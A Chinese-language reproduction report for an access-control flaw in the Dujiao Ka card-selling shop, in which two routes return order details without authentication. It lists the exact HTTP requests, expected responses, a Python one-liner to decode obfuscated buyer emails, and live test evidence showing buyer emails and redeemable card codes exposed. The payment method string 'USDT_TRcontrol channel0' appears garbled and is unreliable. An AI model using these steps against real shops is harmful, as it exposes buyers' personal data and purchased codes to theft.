# 独角数卡 /bill/{order_sn} 与 /detail-order-sn/{order_sn} 匿名订单详情读取

## 前置条件
- 任意已知 16 位高熵订单号 order_sn（从下单流程或泄露渠道获得）。
- 无需任何 Cookie / token / 归属校验，纯匿名即可。

## 复现步骤
1) 路由存在性探测（无 cookie）：
```
GET /bill/<REDACTED><REDACTED> HTTP/2
Host: <target>
```
预期：200 + HTML「出现错误了哟~ / 订单不存在」页（证明路由存在、匿名可达，而非 302 登录跳转）。

2) 读取已知订单详情：
```
GET /bill/<已知order_sn> HTTP/2
Host: <target>
```
预期：200，完整订单字段：订单号、订单名称（商品名 x 数量）、商品单价、实际支付价格、支付方式（如 USDT_TRcontrol channel0）、买家邮箱、订单状态。

3) 第二条匿名路由：
```
GET /detail-order-sn/<已知order_sn> HTTP/2
Host: <target>
```
预期：200，同一邮箱串回显，页面含 data-clipboard-text 兑换凭证区（支付完成态订单可直读卡密）。

## 判据
- 无任何凭证返回 200 + 完整订单字段 = 成立。
- 买家邮箱可能被 Cloudflare 邮箱混淆（data-cfemail="hex"），解码一行即可：
  `python3 -c 'import sys;h="39514c4350";print("".join(chr(int(h[i:i+2],16)^(int(h[:2],16))) for i in range(2,len(h),2)))'`
  （将 hex 换成页面上完整的 data-cfemail 值）
- 支付完成态订单在 /detail-order-sn/{sn} 的 data-clipboard-text 区直接给出兑换凭证。

## 限制与失败常见原因
- order_sn 为 16 位高熵随机串，不可枚举，只能读已知单号，无批量枚举面；若 /user/api/index/query 返回 404，说明该批量枚举入口不可用，属正常。
- 若匿名请求返回 302 登录跳转或「非法请求！」，则该站已加归属校验，判定不成立（证伪条件）。
- 「订单不存在」页（200）≠ 鉴权生效，只是单号无效。

## 实测证据（2026-11-13）
- GET /bill/<order_sn>（无 cookie）→ 200 9095B：订单号、订单名称、单价 ￥24.00、实付 ￥24.00、支付方式 USDT_TRcontrol channel0、买家邮箱（data-cfemail 混淆，解码得真实地址）、状态 待支付。
- GET /detail-order-sn/<order_sn> → 200 10123B，同一混淆邮箱与状态回显，含 data-clipboard-text 区。
- 对照 GET /bill/<REDACTED><REDACTED> → 200 订单不存在页。
- 证据落盘 /opt/artex/data/tasks/15/i14023/{b1.html,d1.html}。